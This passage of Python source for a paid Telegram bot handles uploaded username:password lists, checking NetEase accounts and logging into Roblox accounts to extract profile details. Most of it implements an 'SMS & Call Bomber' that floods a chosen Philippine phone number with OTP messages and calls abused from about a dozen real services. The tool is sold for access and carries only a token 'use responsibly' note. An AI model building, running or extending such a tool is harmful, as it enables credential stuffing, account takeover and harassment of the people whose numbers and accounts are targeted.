            f.write(f"⪻━━━━━━━━━━━═『ɴᴇᴛᴇᴀsᴇ ᴄʜᴇᴄᴋᴇʀ ʀᴇsᴜʟᴛs』═━━━━━━━━━━━⪼\n\n")
            f.write(f"📅 Check Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"📊 Total Accounts: {len(accounts)}\n")
            f.write(f"✅ Success: {CHECKING_IN_PROGRESS[user_id]['success']}\n")
            f.write(f"❌ Failed: {CHECKING_IN_PROGRESS[user_id]['failed']}\n")
            f.write(f"🔐 Invalid Password: {CHECKING_IN_PROGRESS[user_id]['invalid']}\n")
            f.write(f"⚠️ Errors: {CHECKING_IN_PROGRESS[user_id]['errors']}\n\n")
            f.write("⪻━━━━━━━━━━━═『sᴜᴄᴄᴇssғᴜʟ ᴀᴄᴄᴏᴜɴᴛs』═━━━━━━━━━━━⪼\n\n")
            
            for result in success_results:
                f.write(result + "\n\n")
                f.write("─" * 50 + "\n\n")
        
        # Send results file
        with open(results_filepath, 'rb') as f:
            caption = (
                f"✅ **NETEASE CHECKER COMPLETE!** ✅\n\n"
                f"📊 **Results Summary:**\n"
                f"• Total Accounts: **{len(accounts)}**\n"
                f"• Successful: **{CHECKING_IN_PROGRESS[user_id]['success']}**\n"
                f"• Failed: **{CHECKING_IN_PROGRESS[user_id]['failed']}**\n"
                f"• Invalid Password: **{CHECKING_IN_PROGRESS[user_id]['invalid']}**\n"
                f"• Errors: **{CHECKING_IN_PROGRESS[user_id]['errors']}**\n\n"
                f"📁 **Original file:** `{document.file_name}`\n"
                f"⏰ **Completed:** {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                f"✨ *Full results with successful accounts are in the attached file.*"
            )
            
            await context.bot.send_document(
                chat_id=update.message.chat_id,
                document=f,
                filename=results_filename,
                caption=caption,
                parse_mode="Markdown"
            )
        
        # Schedule file deletion
        asyncio.create_task(delete_generated_file(results_filepath))
        
        # Clean up
        del CHECKING_IN_PROGRESS[user_id]
        
    except Exception as e:
        await processing_msg.edit_text(f"❌ **Error during checking:** `{str(e)}`", parse_mode="Markdown")
        logging.error(f"Error in Netease checker: {e}")
    
    AWAITING_NETEASE_FILE.discard(user_id)
    await start(update, context)

# ========== Roblox LOOKUP FUNCTIONS ==========
async def roblox_lookup_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message
    await current_message.edit_text(
        "👾 **ʀᴏʙʟᴏx ᴜsᴇʀ ʟᴏᴏᴋᴜᴘ**\n\n"
        "Please upload a text file containing Roblox accounts.\n\n"
        "📝 *ғᴏʀᴍᴀᴛ:* `username:password`\n\n"
        "✨ *Information retrieved:*\n"
        "• User ID and Profile Info\n"
        "• Account Age and Join Date\n"
        "• Friends & Followers Count\n"
        "• Badges and Groups\n"
        "• Collectibles and Avatar\n\n"
        "⚠️ *Note:* Only public information is retrieved.",
        parse_mode="Markdown"
    )
    AWAITING_ROBLOX_FILE.add(update.effective_user.id)

async def handle_roblox_lookup(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id not in AWAITING_ROBLOX_FILE:
        return

    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ **Please upload a .txt file!**")
        AWAITING_ROBLOX_FILE.discard(user_id)
        return

    processing_msg = await update.message.reply_text("📥 **Downloading file and initializing Roblox lookup...**")

    try:
        file = await document.get_file()
        file_content = await file.download_as_bytearray()
        content_str = file_content.decode('utf-8', errors='ignore')
        accounts = []
        
        for line in content_str.splitlines():
            if ':' in line:
                parts = line.split(':', 1)
                username = parts[0].strip()
                password = parts[1].strip()
                if username and password:
                    accounts.append((username, password))
        
        if not accounts:
            await processing_msg.edit_text("❌ **No valid accounts found in file!**")
            AWAITING_ROBLOX_FILE.discard(user_id)
            return

        await processing_msg.edit_text(f"✅ **Loaded {len(accounts)} accounts**\n\nStarting Roblox user lookup...")

        lookup = RobloxLookup()
        
        # Store lookup progress
        CHECKING_IN_PROGRESS[user_id] = {
            'total': len(accounts),
            'checked': 0,
            'success': 0,
            'failed': 0
        }
        
        results = []
        
        for index, (username, password) in enumerate(accounts, 1):
            try:
                CHECKING_IN_PROGRESS[user_id]['checked'] += 1
                
                # Update progress every 5 accounts
                if index % 5 == 0:
                    progress = CHECKING_IN_PROGRESS[user_id]
                    await processing_msg.edit_text(
                        f"🔍 **Looking up in progress...**\n\n"
                        f"📊 Progress: {progress['checked']}/{progress['total']} accounts\n"
                        f"✅ Success: {progress['success']}\n"
                        f"❌ Failed: {progress['failed']}",
                        parse_mode="Markdown"
                    )
                
                success, result = lookup.get_user_info(username, password)
                
                if success:
                    CHECKING_IN_PROGRESS[user_id]['success'] += 1
                    results.append(result)
                else:
                    CHECKING_IN_PROGRESS[user_id]['failed'] += 1
                    results.append({"USER": username, "PASS": password, "ERROR": str(result)})
                
                await asyncio.sleep(0.2)  # Rate limiting
                
            except Exception as e:
                CHECKING_IN_PROGRESS[user_id]['failed'] += 1
                results.append({"USER": username, "PASS": password, "ERROR": str(e)})
        
        # Create results file
        timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
        results_filename = f"roblox_results_{timestamp}.txt"
        results_filepath = GENERATED_DIR / results_filename
        
        with open(results_filepath, 'w', encoding='utf-8') as f:
            f.write("⪻━━━━━━━━━━━═『ʀᴏʙʟᴏx ʟᴏᴏᴋᴜᴘ ʀᴇsᴜʟᴛs』═━━━━━━━━━━━⪼\n\n")
            f.write(f"📅 Check Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"📊 Total Accounts: {len(accounts)}\n")
            f.write(f"✅ Success: {CHECKING_IN_PROGRESS[user_id]['success']}\n")
            f.write(f"❌ Failed: {CHECKING_IN_PROGRESS[user_id]['failed']}\n\n")
            
            for result in results:
                if "ERROR" in result:
                    f.write(f"❌ ERROR: {result['USER']}:{result['PASS']}\n")
                    f.write(f"   Error: {result['ERROR']}\n\n")
                else:
                    f.write("⪻━━━━━━━━━━━═『ᴀᴄᴄᴏᴜɴᴛ ɪɴғᴏ』═━━━━━━━━━━━⪼\n\n")
                    for key, val in result.items():
                        if key == "Avatar":
                            f.write(f"[✥] {key}: {val}\n")
                        else:
                            f.write(f"[✥] {key}: {val}\n")
                    f.write("\n⫷━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━⫸\n\n")
        
        # Send results file
        with open(results_filepath, 'rb') as f:
            caption = (
                f"✅ **ROBLOX LOOKUP COMPLETE!** ✅\n\n"
                f"📊 **Results Summary:**\n"
                f"• Total Accounts: **{len(accounts)}**\n"
                f"• Successful: **{CHECKING_IN_PROGRESS[user_id]['success']}**\n"
                f"• Failed: **{CHECKING_IN_PROGRESS[user_id]['failed']}**\n\n"
                f"📁 **Original file:** `{document.file_name}`\n"
                f"⏰ **Completed:** {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                f"✨ *Detailed account information is in the attached file.*"
            )
            
            await context.bot.send_document(
                chat_id=update.message.chat_id,
                document=f,
                filename=results_filename,
                caption=caption,
                parse_mode="Markdown"
            )
        
        # Schedule file deletion
        asyncio.create_task(delete_generated_file(results_filepath))
        
        # Clean up
        del CHECKING_IN_PROGRESS[user_id]
        
    except Exception as e:
        await processing_msg.edit_text(f"❌ **Error during lookup:** `{str(e)}`", parse_mode="Markdown")
        logging.error(f"Error in Roblox lookup: {e}")
    
    AWAITING_ROBLOX_FILE.discard(user_id)
    await start(update, context)

# ========== SMS BOMBER FUNCTIONS ==========
async def sms_bomber_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("sms_bomber_menu called with no effective message.")
        return

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await update.callback_query.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ **The Bot Is Maintenance**\n\n"
                "ᴛʜᴇ ʙᴏᴛ ɪs ᴄᴜʀʀᴇɴᴛʟʏ ᴜɴᴅᴇʀɢᴏɪɴɢ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɴɢᴀɪɴ ʟᴀᴛᴇʀ!",
                parse_mode="Markdown"
            )
        return

    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 **Premium Access Required!**\n\n"
                "You need active premium access to use the SMS Bomber. Please use an access key or contact @cluddydumpy to purchase access.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 **Premium Access Required!**\n\n"
                "You need active premium access to use the SMS Bomber. Please use an access key or contact @cluddydumpy to purchase access.",
                parse_mode="Markdown"
            )
        return

    keyboard = [
        [InlineKeyboardButton("💣 ʟᴀᴜɴᴄʜ ᴀᴛᴛᴀᴄᴋ", callback_data="sms_start_attack")],
        [InlineKeyboardButton("⚙️ sᴇʀᴠɪᴄᴇ sᴇʟᴇᴄᴛɪᴏɴ", callback_data="sms_service_selection")],
        [InlineKeyboardButton("ℹ️ ɪɴғᴏ & ᴛᴜᴛᴏʀɪᴀʟ", callback_data="sms_info")],
        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", callback_data="back_to_main_menu")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    menu_text = (
        "💣 **SOLID SMS & CALL BOMBER PRO** 💣\n\n"
        "ᴘᴏᴡᴇʀғᴜʟ ᴀᴅᴠᴀɴᴄᴇᴅ sᴍs ᴀɴᴅ ᴄᴀʟʟ ʙᴏᴍʙɪɴɢ ᴛᴏᴏʟ\n\n"
        "✨ **ғᴇᴀᴛᴜʀᴇs:**\n"
        "• 12+ ᴅɪғғᴇʀᴇɴᴛ sᴍs sᴇʀᴠɪᴄᴇs\n"
        "• ᴄᴀʟʟ ʙᴏᴍʙɪɴɢ sᴜᴘᴘᴏʀᴛ\n"
        "• ᴄᴜsᴛᴏᴍ sᴍs ᴍᴇssᴀɢɪɴɢ\n"
        "• ᴀsʏɴᴄ ʙᴀᴛᴄʜ ᴘʀᴏᴄᴇssɪɴɢ\n"
        "• ʀᴇᴀʟ-ᴛɪᴍᴇ sᴛᴀᴛɪsᴛɪᴄs\n\n"
        "⚠️ **ᴜsᴇ ʀᴇsᴘᴏɴsɪʙʟʏ!**"
    )
    
    if update.callback_query:
        await current_message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

async def sms_start_attack(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("sms_start_attack called with no effective message.")
        return

    user_id = update.effective_user.id
    
    # Check if user has selected services
    if 'sms_selected_services' not in context.user_data:
        await sms_service_selection_menu(update, context)
        return

    AWAITING_SMS_NUMBER.add(user_id)
    
    message_text = (
        "📱 **TARGET NUMBER INPUT** 📱\n\n"
        "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴛʜᴇ ᴛᴀʀɢᴇᴛ ᴘʜᴏɴᴇ ɴᴜᴍʙᴇʀ:\n\n"
        "✨ **ғᴏʀᴍᴀᴛs ᴀᴄᴄᴇᴘᴛᴇᴅ:**\n"
        "• `09123456789`\n"
        "• `9123456789`\n"
        "• `+639123456789`\n\n"
        "📍 **ɴᴏᴛᴇ:** ᴏɴʟʏ ᴘʜɪʟɪᴘᴘɪɴᴇ ɴᴜᴍʙᴇʀs ᴀʀᴇ sᴜᴘᴘᴏʀᴛᴇᴅ\n\n"
        "ᴛʏᴘᴇ `/cancel` ᴛᴏ ᴄᴀɴᴄᴇʟ"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="sms_bomber_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_sms_number(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SMS_NUMBER:
        return

    number_input = update.message.text.strip()
    
    # Validate phone number format
    import re
    if not re.match(r'^(09\d{9}|9\d{9}|\+639\d{9})$', number_input.replace(' ', '')):
        await update.message.reply_text(
            "❌ **Invalid phone number format!**\n\n"
            "ᴘʟᴇᴀsᴇ ᴜsᴇ ᴏɴᴇ ᴏғ ᴛʜᴇsᴇ ғᴏʀᴍᴀᴛs:\n"
            "• `09123456789`\n"
            "• `9123456789`\n"
            "• `+639123456789`\n\n"
            "ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ:",
            parse_mode="Markdown"
        )
        return
    
    context.user_data['sms_target_number'] = number_input
    AWAITING_SMS_NUMBER.discard(user_id)
    AWAITING_SMS_AMOUNT.add(user_id)
    
    message_text = (
        "🎯 **ATTACK INTENSITY** 🎯\n\n"
        "ʜᴏᴡ ᴍᴀɴʏ ʙᴀᴛᴄʜᴇs ᴅᴏ ʏᴏᴜ ᴡᴀɴᴛ ᴛᴏ sᴇɴᴅ?\n"
        "(ᴇᴀᴄʜ ʙᴀᴛᴄʜ = ᴀʟʟ sᴇʟᴇᴄᴛᴇᴅ sᴇʀᴠɪᴄᴇs)\n\n"
        "✨ **ʀᴇᴄᴏᴍᴍᴇɴᴅᴇᴅ:** 1-10 ʙᴀᴛᴄʜᴇs\n"
        "⚠️ **ᴍᴀxɪᴍᴜᴍ:** 100 ʙᴀᴛᴄʜᴇs\n\n"
        "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴀ ɴᴜᴍʙᴇʀ:"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ ᴄᴀɴᴄᴇʟ", callback_data="sms_bomber_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_sms_amount(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_SMS_AMOUNT:
        return

    try:
        amount = int(update.message.text.strip())
        
        if amount < 1:
            await update.message.reply_text(
                "❌ **Amount must be at least 1!**\n\n"
                "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴀ ᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ:",
                parse_mode="Markdown"
            )
            return
        
        if amount > 100:
            await update.message.reply_text(
                "⚠️ **Amount capped at 100!**\n\n"
                "sᴇᴛᴛɪɴɢ ᴀᴍᴏᴜɴᴛ ᴛᴏ 100...",
                parse_mode="Markdown"
            )
            amount = 100
        
        context.user_data['sms_amount'] = amount
        
        # Check if custom SMS service is selected
        selected_services = context.user_data.get('sms_selected_services', [])
        if "CUSTOM_SMS" in selected_services:
            AWAITING_SMS_AMOUNT.discard(user_id)
            AWAITING_CUSTOM_SENDER.add(user_id)
            
            message_text = (
                "✍️ **CUSTOM SMS SENDER NAME** ✍️\n\n"
                "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴛʜᴇ sᴇɴᴅᴇʀ ɴᴀᴍᴇ ғᴏʀ ᴄᴜsᴛᴏᴍ sᴍs:\n\n"
                "✨ **ᴇxᴀᴍᴘʟᴇs:**\n"
                "• ᴀɴᴛʀᴀx\n"
                "• ᴜsᴇʀ\n"
                "• ʏᴏᴜʀ ɴᴀᴍᴇ\n\n"
                "ᴛʜɪs ᴡɪʟʟ ᴀᴘᴘᴇᴀʀ ᴀs ᴛʜᴇ sᴇɴᴅᴇʀ ɪɴ ᴛʜᴇ sᴍs."
            )
            
            keyboard = [[InlineKeyboardButton("⬅️ sᴋɪᴘ", callback_data="sms_skip_sender")]]
            reply_markup = InlineKeyboardMarkup(keyboard)
            
            await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
        else:
            await launch_sms_attack(update, context)
            
    except ValueError:
        await update.message.reply_text(
            "❌ **Invalid input!**\n\n"
            "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴀ ᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ:",
            parse_mode="Markdown"
        )

async def handle_custom_sender(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_CUSTOM_SENDER:
        return

    sender_name = update.message.text.strip()
    context.user_data['sms_sender_name'] = sender_name
    
    AWAITING_CUSTOM_SENDER.discard(user_id)
    AWAITING_CUSTOM_MESSAGE.add(user_id)
    
    message_text = (
        "💬 **CUSTOM SMS MESSAGE** 💬\n\n"
        "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴛʜᴇ ᴍᴇssᴀɢᴇ ғᴏʀ ᴄᴜsᴛᴏᴍ sᴍs:\n\n"
        "✨ **ᴇxᴀᴍᴘʟᴇs:**\n"
        "• ʜᴇʟʟᴏ ᴛʜᴇʀᴇ!\n"
        "• ᴛᴇsᴛ ᴍᴇssᴀɢᴇ\n"
        "• ʏᴏᴜʀ ᴄᴜsᴛᴏᴍ ᴛᴇxᴛ\n\n"
        "⚠️ **ɴᴏᴛᴇ:** ᴛʜᴇ ᴍᴇssᴀɢᴇ ᴡɪʟʟ ʙᴇ ᴀᴜᴛᴏᴍᴀᴛɪᴄᴀʟʟʏ ᴀᴘᴘᴇɴᴅᴇᴅ ᴡɪᴛʜ ᴀ sᴇᴄᴜʀɪᴛʏ sᴜғғɪx"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ sᴋɪᴘ", callback_data="sms_skip_message")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_custom_message(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_CUSTOM_MESSAGE:
        return

    message_text = update.message.text.strip()
    context.user_data['sms_message'] = message_text
    
    AWAITING_CUSTOM_MESSAGE.discard(user_id)
    
    await launch_sms_attack(update, context)

async def sms_skip_sender(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    context.user_data['sms_sender_name'] = "User"
    
    AWAITING_CUSTOM_SENDER.discard(query.from_user.id)
    AWAITING_CUSTOM_MESSAGE.add(query.from_user.id)
    
    message_text = (
        "💬 **CUSTOM SMS MESSAGE** 💬\n\n"
        "ᴘʟᴇᴀsᴇ ᴇɴᴛᴇʀ ᴛʜᴇ ᴍᴇssᴀɢᴇ ғᴏʀ ᴄᴜsᴛᴏᴍ sᴍs:\n\n"
        "✨ **ᴇxᴀᴍᴘʟᴇs:**\n"
        "• ʜᴇʟʟᴏ ᴛʜᴇʀᴇ!\n"
        "• ᴛᴇsᴛ ᴍᴇssᴀɢᴇ\n"
        "• ʏᴏᴜʀ ᴄᴜsᴛᴏᴍ ᴛᴇxᴛ\n\n"
        "⚠️ **ɴᴏᴛᴇ:** ᴛʜᴇ ᴍᴇssᴀɢᴇ ᴡɪʟʟ ʙᴇ ᴀᴜᴛᴏᴍᴀᴛɪᴄᴀʟʟʏ ᴀᴘᴘᴇɴᴅᴇᴅ ᴡɪᴛʜ ᴀ sᴇᴄᴜʀɪᴛʏ sᴜғғɪx"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ sᴋɪᴘ", callback_data="sms_skip_message")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def sms_skip_message(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    context.user_data['sms_message'] = "Test Message"
    
    AWAITING_CUSTOM_MESSAGE.discard(query.from_user.id)
    
    await launch_sms_attack(update, context)

async def launch_sms_attack(update: Update, context: CallbackContext):
    current_message: Message = None
    user_id = 0
    
    if update.message:
        current_message = update.message
        user_id = update.message.from_user.id
    elif update.callback_query:
        current_message = update.callback_query.message
        user_id = update.callback_query.from_user.id
        await update.callback_query.answer()
    
    # Get attack parameters
    target_number = context.user_data.get('sms_target_number')
    amount = context.user_data.get('sms_amount', 1)
    selected_services = context.user_data.get('sms_selected_services', [])
    sender_name = context.user_data.get('sms_sender_name', 'User')
    message = context.user_data.get('sms_message', 'Test Message')
    
    # Initialize bomber
    bomber = SMSBomber()
    bomber.set_custom_data(sender_name, message)
    
    # Clear state
    AWAITING_SMS_NUMBER.discard(user_id)
    AWAITING_SMS_AMOUNT.discard(user_id)
    AWAITING_CUSTOM_SENDER.discard(user_id)
    AWAITING_CUSTOM_MESSAGE.discard(user_id)
    
    # Send initial status
    status_message = await current_message.reply_text(
        f"💣 **LAUNCHING ATTACK!** 💣\n\n"
        f"• **ᴛᴀʀɢᴇᴛ:** `{target_number}`\n"
        f"• **ʙᴀᴛᴄʜᴇs:** `{amount}`\n"
        f"• **sᴇʀᴠɪᴄᴇs:** `{len(selected_services)}`\n"
        f"• **sᴛᴀᴛᴜs:** ɪɴɪᴛɪᴀʟɪᴢɪɴɢ...\n\n"
        f"ᴘʟᴇᴀsᴇ ᴡᴀɪᴛ, ᴛʜɪs ᴍᴀʏ ᴛᴀᴋᴇ ᴀ ᴡʜɪʟᴇ...",
        parse_mode="Markdown"
    )
    
    # Store status for updates
    SMS_BOMBER_STATUS[user_id] = {
        'message_id': status_message.message_id,
        'chat_id': status_message.chat_id,
        'success': 0,
        'failed': 0,
        'current_batch': 0,
        'total_batches': amount
    }
    
    # Run attack in background
    asyncio.create_task(run_sms_attack_async(update, context, bomber, target_number, amount, selected_services))

async def run_sms_attack_async(update: Update, context: CallbackContext, bomber, target_number, amount, selected_services):
    user_id = update.effective_user.id
    
    try:
        # Execute attack
        results = await bomber.execute_attack(target_number, amount, selected_services)
        
        # Update final status
        status_info = SMS_BOMBER_STATUS.get(user_id)
        if status_info:
            try:
                await context.bot.edit_message_text(
                    chat_id=status_info['chat_id'],
                    message_id=status_info['message_id'],
                    text=(
                        f"✅ **ATTACK COMPLETED!** ✅\n\n"
                        f"• **ᴛᴀʀɢᴇᴛ:** `{target_number}`\n"
                        f"• **ʙᴀᴛᴄʜᴇs:** `{amount}`\n"
                        f"• **sᴇʀᴠɪᴄᴇs:** `{len(selected_services)}`\n\n"
                        f"📊 **RESULTS:**\n"
                        f"• ✅ **sᴜᴄᴄᴇssғᴜʟ:** `{results['success']}`\n"
                        f"• ❌ **ғᴀɪʟᴇᴅ:** `{results['failed']}`\n"
                        f"• 📊 **ᴛᴏᴛᴀʟ:** `{results['total']}`\n\n"
                        f"⏱️ **ᴛɪᴍᴇ:** {datetime.datetime.now().strftime('%H:%M:%S')}\n\n"
                        f"✨ **ᴛʜᴀɴᴋ ʏᴏᴜ ғᴏʀ ᴜsɪɴɢ sᴏʟɪᴅ ʙᴏᴍʙᴇʀ ᴘʀᴏ!**"
                    ),
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("💣 ʟᴀᴜɴᴄʜ ᴀɴᴏᴛʜᴇʀ", callback_data="sms_start_attack")],
                        [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ ᴛᴏ ᴍᴇɴᴜ", callback_data="sms_bomber_menu")]
                    ])
                )
            except Exception as e:
                logging.error(f"Error updating attack status: {e}")
        
        # Clean up
        if user_id in SMS_BOMBER_STATUS:
            del SMS_BOMBER_STATUS[user_id]
        
        # Clear user data
        context.user_data.pop('sms_target_number', None)
        context.user_data.pop('sms_amount', None)
        context.user_data.pop('sms_sender_name', None)
        context.user_data.pop('sms_message', None)
        
        logging.info(f"SMS attack completed for user {user_id}: {results}")
        
    except Exception as e:
        logging.error(f"Error in SMS attack: {e}")
        
        # Send error message
        try:
            await context.bot.send_message(
                chat_id=update.effective_chat.id,
                text=f"❌ **ATTACK FAILED!**\n\nError: `{str(e)}`\n\nPlease try again later.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 ᴛʀʏ ᴀɢᴀɪɴ", callback_data="sms_start_attack")],
                    [InlineKeyboardButton("⬅️ ʙᴀᴄᴋ", callback_data="sms_bomber_menu")]
                ])
            )
        except:
            pass
        
        # Clean up
        if user_id in SMS_BOMBER_STATUS:
            del SMS_BOMBER_STATUS[user_id]

async def sms_service_selection_menu(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("sms_service_selection_menu called with no effective message.")
        return

    user_id = update.effective_user.id
    
    # Get selected services or initialize
    selected_services = context.user_data.get('sms_selected_services', [])
    
    services_list = [
        ("CUSTOM_SMS", "Personalized SMS messaging"),
        ("EZLOAN", "Loan service OTP"),
        ("XPRESS", "Xpress PH delivery service"),
        ("ABENSON", "Appliance store OTP"),
        ("EXCELLENT_LENDING", "Loan provider"),
        ("FORTUNE_PAY", "Payment service"),
        ("WEMOVE", "Moving service"),
        ("LBC", "LBC Connect delivery"),
        ("PICKUP_COFFEE", "Coffee shop app"),
        ("HONEY_LOAN", "Loan service"),
        ("KOMO_PH", "Digital banking"),
        ("S5_OTP", "Gaming platform"),
        ("CALL_BOMB", "Call bombing service")
    ]
    
    # Create keyboard
    keyboard = []
    for i, (service, description) in enumerate(services_list):
        is_selected = service in selected_services
        emoji = "✅" if is_selected else "⬜"
        button_text = f"{emoji} {service.replace('_', ' ').title()}"
        callback_data = f"sms_toggle_{service}"
        keyboard.append([InlineKeyboardButton(button_text, callback_data=callback_data)])
    
    keyboard.append([
        InlineKeyboardButton("✅ sᴇʟᴇᴄᴛ ᴀʟʟ", callback_data="sms_select_all"),
        InlineKeyboardButton("❌ ᴄʟᴇᴀʀ ᴀʟʟ", callback_data="sms_clear_all")
    ])
    keyboard.append([InlineKeyboardButton("💣 sᴛᴀʀᴛ ᴀᴛᴛᴀᴄᴋ", callback_data="sms_start_attack")])
    keyboard.append([InlineKeyboardButton("⬅️ ʙᴀᴄᴋ", callback_data="sms_bomber_menu")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    menu_text = (
        "⚙️ **SERVICE SELECTION** ⚙️\n\n"
        f"**Currently selected:** `{len(selected_services)}` services\n\n"
        "**Available services:**\n"
        "• Custom SMS: Send personalized messages\n"
        "• Call Bomb: Phone call bombing\n"
        "• 11 other SMS services\n\n"
        "**Click to toggle selection**"
    )
    
    if update.callback_query:
        await current_message.edit_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(menu_text, reply_markup=reply_markup, parse_mode="Markdown")

async def sms_toggle_service(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    service = query.data.replace("sms_toggle_", "")
    user_id = query.from_user.id
    
    # Get current selection
    selected_services = context.user_data.get('sms_selected_services', [])
    
    # Toggle service
    if service in selected_services:
        selected_services.remove(service)
    else:
        selected_services.append(service)
    
    # Update user data
    context.user_data['sms_selected_services'] = selected_services
    
    # Refresh menu
    await sms_service_selection_menu(update, context)

async def sms_select_all(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    # Select all services
    all_services = [
        "CUSTOM_SMS", "EZLOAN", "XPRESS", "ABENSON", "EXCELLENT_LENDING",
        "FORTUNE_PAY", "WEMOVE", "LBC", "PICKUP_COFFEE", "HONEY_LOAN",
        "KOMO_PH", "S5_OTP", "CALL_BOMB"
    ]
    
    context.user_data['sms_selected_services'] = all_services
    
    # Refresh menu
    await sms_service_selection_menu(update, context)

async def sms_clear_all(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    # Clear all services
    context.user_data['sms_selected_services'] = []
    
    # Refresh menu
    await sms_service_selection_menu(update, context)

async def sms_info(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        logging.warning("sms_info called with no effective message.")
        return

    info_text = (
        "ℹ️ **SOLID SMS & CALL BOMBER PRO** ℹ️\n\n"
        "✨ **ABOUT THIS TOOL:**\n"
        "Advanced multi-service SMS and call bombing tool with 12+ different services.\n\n"
        "🔧 **FEATURES:**\n"
        "• Custom SMS messaging with personalization\n"
        "• Call bombing service integration\n"
        "• Multiple Philippine-based services\n"
        "• Async concurrent processing\n"
        "• Real-time statistics tracking\n"
        "• Service selection options\n\n"
        "⚠️ **IMPORTANT NOTES:**\n"
        "1. Use valid Philippine phone numbers only\n"
        "2. Don't exceed reasonable limits\n"
        "3. Use responsibly and ethically\n"
        "4. Some services may have rate limits\n"
        "5. Call bombing service may have delays\n\n"
        "📱 **SUPPORTED FORMATS:**\n"
        "• 09123456789\n"
        "• 9123456789\n"
        "• +639123456789\n\n"
        "🔒 **SECURITY:**\n"
        "All attacks are logged for security purposes.\n\n"
        "👨💻 **DEVELOPER:** @cluddydumpy"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ ʙᴀᴄᴋ", callback_data="sms_bomber_menu")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(info_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(info_text, reply_markup=reply_markup, parse_mode="Markdown")

# ========== ADMIN FUNCTIONS ==========
async def admin_panel(update: Update, context: CallbackContext):
